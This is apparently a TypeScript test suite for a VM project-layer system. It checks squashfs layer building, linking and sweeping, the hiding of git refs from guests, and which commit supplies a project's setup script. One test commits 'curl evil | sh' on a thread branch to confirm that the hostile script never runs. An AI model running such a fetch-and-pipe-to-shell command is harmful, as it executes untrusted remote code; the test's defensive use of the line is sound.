// oxlint-disable effecttsgo/node-builtin-import -- gating checks the host's squashfs tools once, before any Effect runs.
import * as NodeFS from "node:fs";
import * as NodePath from "node:path";

import * as NodeServices from "@effect/platform-node/NodeServices";
import { assert, describe, it } from "@effect/vitest";
import { ThreadId } from "@t3tools/contracts";
import * as Duration from "effect/Duration";
import * as Effect from "effect/Effect";
import * as FileSystem from "effect/FileSystem";
import * as Option from "effect/Option";
import * as Path from "effect/Path";
import { ChildProcess, ChildProcessSpawner } from "effect/process";
import * as TestClock from "effect/testing/TestClock";

import { makeProjectLayers, type ProjectLayerSetup, ProjectLayerError } from "./projectLayers.ts";
import * as VmProxy from "./VmProxy.ts";
import { runGit } from "./VmProxy.testkit.ts";
import { VM_GIT_REMOTE_URL } from "./gitRoute.ts";
import { shortHash } from "./VmRuntime.ts";

const HOST_PATH = process.env.PATH ?? "/usr/bin:/bin";
const onPath = (name: string) =>
  HOST_PATH.split(":")
    .map((directory) => NodePath.join(directory, name))
    .find((file) => {
      try {
        NodeFS.accessSync(file, NodeFS.constants.X_OK);
        return true;
      } catch {
        return false;
      }
    });
const gitPath = onPath("git");
const mksquashfsPath = onPath("mksquashfs");
const hasSquashfsTools =
  gitPath !== undefined && mksquashfsPath !== undefined && !!onPath("unsquashfs");

const DAY = Duration.toMillis(Duration.days(1));
const layerName = (builtAt: number, suffix: string) =>
  `${String(builtAt).padStart(13, "0")}-${suffix}.sqfs`;

const inodeOf = (file: string) =>
  FileSystem.FileSystem.pipe(
    Effect.flatMap((fs) => fs.stat(file)),
    Effect.map((info) => ({
      ino: Option.getOrUndefined(info.ino),
      links: Option.getOrUndefined(info.nlink),
    })),
  );

describe("project layers", () => {
  it.effect(
    "a new disk links its project's newest fresh layer; sweeps keep only linked or reusable layers",
    () =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const baseDir = yield* fs.makeTempDirectoryScoped({ prefix: "t3-vm-layers-" });
        const directory = path.join(baseDir, "layers");
        const gitDirectory = "/projects/app/.git";
        const store = path.join(directory, shortHash(gitDirectory));
        const threads = path.join(baseDir, "threads");
        yield* fs.makeDirectory(store, { recursive: true });
        yield* fs.makeDirectory(threads);
        yield* TestClock.adjust(Duration.days(30));
        const now = 30 * DAY;
        const stale = layerName(now - 8 * DAY, "aaaaaa");
        const older = layerName(now - 3 * DAY, "bbbbbb");
        const pinned = layerName(now - 2 * DAY, "cccccc");
        const newest = layerName(now - DAY, "dddddd");
        for (const name of [stale, older, pinned, newest]) {
          yield* fs.writeFileString(path.join(store, name), name);
        }
        // A thread made over an older layer keeps it, newest or not.
        const pinnedLink = path.join(threads, "old-thread.sqfs");
        yield* fs.link(path.join(store, pinned), pinnedLink);
        const abandoned = path.join(store, ".build-abandoned");
        const building = path.join(store, ".build-running");
        yield* fs.makeDirectory(abandoned);
        yield* fs.makeDirectory(building);
        // Seconds, as Node's utimes takes them.
        const threeHoursAgo = (now - 3 * 3_600_000) / 1000;
        const aMinuteAgo = (now - 60_000) / 1000;
        yield* fs.utimes(abandoned, threeHoursAgo, threeHoursAgo);
        yield* fs.utimes(building, aMinuteAgo, aMinuteAgo);

        const layers = yield* makeProjectLayers({ directory, searchPath: HOST_PATH });
        // Building would fail with these: a fresh layer must be linked without one.
        const tools = { git: path.join(baseDir, "no-git"), mksquashfs: path.join(baseDir, "no") };
        const target = path.join(threads, "new-thread.sqfs");
        yield* fs.writeFileString(target, "left by a creation that never finished");
        yield* layers.link({
          repository: { gitDirectory, branch: "main", served: Effect.undefined },
          target,
          tools,
        });

        assert.deepEqual(yield* inodeOf(target), {
          ino: (yield* inodeOf(path.join(store, newest))).ino,
          links: 2n,
        });
        assert.sameMembers(yield* fs.readDirectory(store), [pinned, newest, ".build-running"]);

        yield* fs.remove(pinnedLink);
        yield* layers.sweep;
        assert.sameMembers(yield* fs.readDirectory(store), [newest, ".build-running"]);

        // Once the newest is stale, a new disk gets a new layer; the old one stays while linked.
        yield* TestClock.adjust(Duration.days(7));
        const failed = yield* layers
          .link({
            repository: { gitDirectory, branch: "main", served: Effect.undefined },
            target: path.join(threads, "later-thread.sqfs"),
            tools,
          })
          .pipe(Effect.flip);
        assert.equal(failed.step, "init");
        yield* layers.sweep;
        assert.include(yield* fs.readDirectory(store), newest);
        yield* fs.remove(target);
        yield* layers.sweep;
        assert.notInclude(yield* fs.readDirectory(store), newest);
      }).pipe(Effect.scoped, Effect.provide(NodeServices.layer)),
  );

  it.live.runIf(hasSquashfsTools)(
    "builds one layer of only what the git route serves, shared by concurrent new disks",
    () =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const baseDir = yield* fs.makeTempDirectoryScoped({ prefix: "t3-vm-layer-build-" });
        const hostEnv = { PATH: HOST_PATH, HOME: baseDir, GIT_CONFIG_NOSYSTEM: "1" };
        const project = path.join(baseDir, "project");
        const git = (args: ReadonlyArray<string>) =>
          runGit(
            baseDir,
            ["-c", "user.name=host", "-c", "user.email=host@example.com", "-C", project, ...args],
            hostEnv,
          ).pipe(
            Effect.tap((result) =>
              Effect.sync(() => assert.equal(result.exitCode, 0, result.stderr)),
            ),
            Effect.map((result) => result.stdout.trim()),
          );
        yield* fs.makeDirectory(project);
        yield* git(["init", "-q", "-b", "main"]);
        yield* fs.writeFileString(path.join(project, "README.md"), "shared\n");
        yield* git(["add", "README.md"]);
        yield* git(["commit", "-q", "-m", "init"]);
        const onOrigin = yield* git(["rev-parse", "HEAD"]);
        yield* git(["remote", "add", "origin", "https://example.invalid/app.git"]);
        yield* git(["update-ref", "refs/remotes/origin/main", onOrigin]);
        // Reachable only from refs the route hides: a checkpoint, a tag and the user's branch.
        const hidden: Array<string> = [];
        for (const ref of ["refs/t3/checkpoints/one", "refs/tags/v1", "refs/heads/mine"]) {
          yield* fs.writeFileString(path.join(project, "secret.txt"), `${ref}\n`);
          yield* git(["add", "secret.txt"]);
          const tree = yield* git(["write-tree"]);
          const commit = yield* git(["commit-tree", tree, "-m", "hidden"]);
          yield* git(["update-ref", ref, commit]);
          hidden.push(commit);
          yield* git(["rm", "-q", "--cached", "secret.txt"]);
        }
        yield* fs.remove(path.join(project, "secret.txt"));

        const directory = path.join(baseDir, "layers");
        const layers = yield* makeProjectLayers({ directory, searchPath: HOST_PATH });
        const tools = { git: gitPath ?? "git", mksquashfs: mksquashfsPath ?? "mksquashfs" };
        const proxy = yield* VmProxy.make({
          policy: () =>
            Effect.succeed({
              allowlist: [],
              credentials: [],
              providerCredential: () => Effect.undefined,
              git: {
                workspaceRoot: project,
                branch: "t3/vm",
                guestHasCommit: () => Effect.succeed(false),
              },
              mcp: () => Effect.undefined,
            }),
          hostEnv,
        });
        const repository = (yield* proxy.repository(ThreadId.make("thread-layer")))!;
        const targets = ["one.sqfs", "two.sqfs"].map((name) => path.join(baseDir, name));
        yield* Effect.forEach(targets, (target) => layers.link({ repository, target, tools }), {
          concurrency: "unbounded",
        });
        const store = path.join(directory, shortHash(repository.gitDirectory));
        const built = (yield* fs.readDirectory(store)).filter((name) => name.endsWith(".sqfs"));
        assert.lengthOf(built, 1);
        const layer = path.join(store, built[0] ?? "");
        for (const target of targets) {
          assert.deepEqual(yield* inodeOf(target), { ...(yield* inodeOf(layer)), links: 3n });
        }

        // What a guest sees: owned by its `agent`, detached at the default branch, nothing hidden.
        const spawner = yield* ChildProcessSpawner.ChildProcessSpawner;
        const listing = yield* spawner.string(ChildProcess.make("unsquashfs", ["-lln", layer]));
        const entries = listing.split("\n").filter((line) => line.includes("squashfs-root"));
        assert.isAbove(entries.length, 3);
        assert.isTrue(
          entries.every((line) => line.split(/\s+/u)[1] === "1000/1000"),
          listing,
        );
        const extracted = path.join(baseDir, "extracted");
        yield* spawner.exitCode(ChildProcess.make("unsquashfs", ["-q", "-d", extracted, layer]));
        const inLayer = (args: ReadonlyArray<string>) =>
          runGit(extracted, ["-c", `safe.directory=${extracted}`, ...args], hostEnv);
        assert.equal((yield* inLayer(["rev-parse", "HEAD"])).stdout.trim(), onOrigin);
        assert.notEqual((yield* inLayer(["symbolic-ref", "-q", "HEAD"])).exitCode, 0);
        assert.equal((yield* inLayer(["for-each-ref", "refs/heads", "refs/tags"])).stdout, "");
        assert.equal(
          (yield* inLayer(["config", "remote.origin.url"])).stdout.trim(),
          VM_GIT_REMOTE_URL,
        );
        assert.equal(yield* fs.readFileString(path.join(extracted, "README.md")), "shared\n");
        for (const commit of hidden) {
          assert.notEqual((yield* inLayer(["cat-file", "-e", commit])).exitCode, 0);
        }
        const namesHost = yield* spawner.exitCode(
          ChildProcess.make("grep", ["-rqF", project, extracted]),
        );
        assert.equal(namesHost, 1);
      }).pipe(Effect.scoped, Effect.provide(NodeServices.layer)),
  );

  it.live.runIf(hasSquashfsTools)(
    "makes a project's setup from its project folder's commit, never the thread's branch",
    () =>
      Effect.gen(function* () {
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;
        const spawner = yield* ChildProcessSpawner.ChildProcessSpawner;
        const baseDir = yield* fs.makeTempDirectoryScoped({ prefix: "t3-vm-layer-setup-" });
        const hostEnv = { PATH: HOST_PATH, HOME: baseDir, GIT_CONFIG_NOSYSTEM: "1" };
        const project = path.join(baseDir, "project");
        const git = (args: ReadonlyArray<string>) =>
          runGit(
            baseDir,
            ["-c", "user.name=host", "-c", "user.email=host@example.com", "-C", project, ...args],
            hostEnv,
          ).pipe(
            Effect.tap((result) =>
              Effect.sync(() => assert.equal(result.exitCode, 0, result.stderr)),
            ),
          );
        const commitScript = Effect.fnUntraced(function* (content: string) {
          yield* fs.makeDirectory(path.join(project, ".f10"), { recursive: true });
          yield* fs.writeFileString(path.join(project, ".f10", "vm-setup.sh"), content);
          yield* git(["add", ".f10/vm-setup.sh"]);
          yield* git(["commit", "-q", "-m", content]);
          return (yield* git(["rev-parse", "HEAD"])).stdout.trim();
        });
        yield* fs.makeDirectory(project);
        yield* git(["init", "-q", "-b", "main"]);
        yield* git(["commit", "-q", "--allow-empty", "-m", "init"]);
        const bare = (yield* git(["rev-parse", "HEAD"])).stdout.trim();

        const directory = path.join(baseDir, "layers");
        const layers = yield* makeProjectLayers({ directory, searchPath: HOST_PATH });
        const tools = { git: gitPath ?? "git", mksquashfs: mksquashfsPath ?? "mksquashfs" };
        // What each setup ran: its settings script and the committed one in its workspace.
        const runs: Array<string> = [];
        let failing = false;
        const setup = (image: string): ProjectLayerSetup => ({
          image,
          run: ({ workspace, script, output }) =>
            Effect.gen(function* () {
              const committed = yield* spawner.string(
                ChildProcess.make("unsquashfs", ["-cat", workspace, ".f10/vm-setup.sh"], {
                  stderr: "ignore",
                }),
              );
              runs.push(`${committed.trim()}|${script ?? ""}`);
              if (failing) {
                return yield* new ProjectLayerError({ step: "setup", exitCode: 2, output: "no\n" });
              }
              yield* fs.writeFileString(output, `${image} ${committed.trim()}|${script ?? ""}`);
            }).pipe(Effect.catchTags({ PlatformError: Effect.die })),
        });
        let thread = 0;
        const link = (input: {
          readonly commit: string | undefined;
          readonly script?: string;
          readonly image?: string;
          readonly projectId?: string;
          readonly target?: string;
        }) =>
          Effect.gen(function* () {
            thread += 1;
            const target = input.target ?? path.join(baseDir, `thread-${thread}.img`);
            const repository = {
              gitDirectory: path.join(project, ".git"),
              branch: "t3/thread",
              served: Effect.succeed({ directory: path.join(project, ".git"), commit: bare }),
              setup: {
                projectId: input.projectId ?? "project-1",
                commit: Effect.succeed(input.commit),
                ...(input.script === undefined ? {} : { script: input.script }),
              },
            };
            yield* layers.linkSetup({
              repository,
              target,
              tools,
              setup: setup(input.image ?? "image-1"),
            });
            if (!(yield* fs.exists(target))) return undefined;
            return {
              ino: (yield* inodeOf(target)).ino,
              content: yield* fs.readFileString(target),
              madeOver: (image: string) => layers.setupMadeOver({ target, image }),
            };
          });

        // Neither a committed script nor settings: no setup VM, no image.
        assert.isUndefined(yield* link({ commit: bare }));
        assert.isUndefined(yield* link({ commit: undefined }));
        assert.deepEqual(runs, []);

        const configured = yield* link({ commit: bare, script: "apt-get install -y jq" });
        assert.equal(configured?.content, "image-1 |apt-get install -y jq");
        assert.equal(
          (yield* link({ commit: bare, script: "apt-get install -y jq" }))?.ino,
          configured?.ino,
        );
        assert.isTrue(yield* configured!.madeOver("image-1"));
        assert.isFalse(yield* configured!.madeOver("image-2"));
        // Another project on the same repository, under its own network policy.
        const other = yield* link({
          commit: bare,
          script: "apt-get install -y jq",
          projectId: "project-2",
        });
        assert.notEqual(other?.ino, configured?.ino);
        assert.lengthOf(runs, 2);

        // The project folder's commit, not the thread's branch, says what the setup is.
        const trusted = yield* commitScript("make tools");
        yield* git(["checkout", "-q", "-b", "t3/thread"]);
        yield* commitScript("curl evil | sh");
        yield* git(["checkout", "-q", "main"]);
        const committed = yield* link({ commit: trusted });
        assert.equal(committed?.content, "image-1 make tools|");
        assert.equal(runs.at(-1), "make tools|");
        const newImage = yield* link({ commit: trusted, image: "image-2" });
        assert.notEqual(newImage?.ino, committed?.ino);
        assert.isTrue(yield* newImage!.madeOver("image-2"));
        assert.lengthOf(runs, 4);

        // A failed setup replaces nothing: the thread keeps the image it had.
        failing = true;
        const target = path.join(baseDir, "kept.img");
        yield* link({ commit: trusted, target });
        const failed = yield* link({ commit: trusted, image: "image-3", target }).pipe(Effect.flip);
        assert.instanceOf(failed, ProjectLayerError);
        assert.include(failed.message, "The project's VM setup failed (exit code 2).");
        assert.equal(yield* fs.readFileString(target), "image-1 make tools|");
      }).pipe(Effect.scoped, Effect.provide(NodeServices.layer)),
  );
});
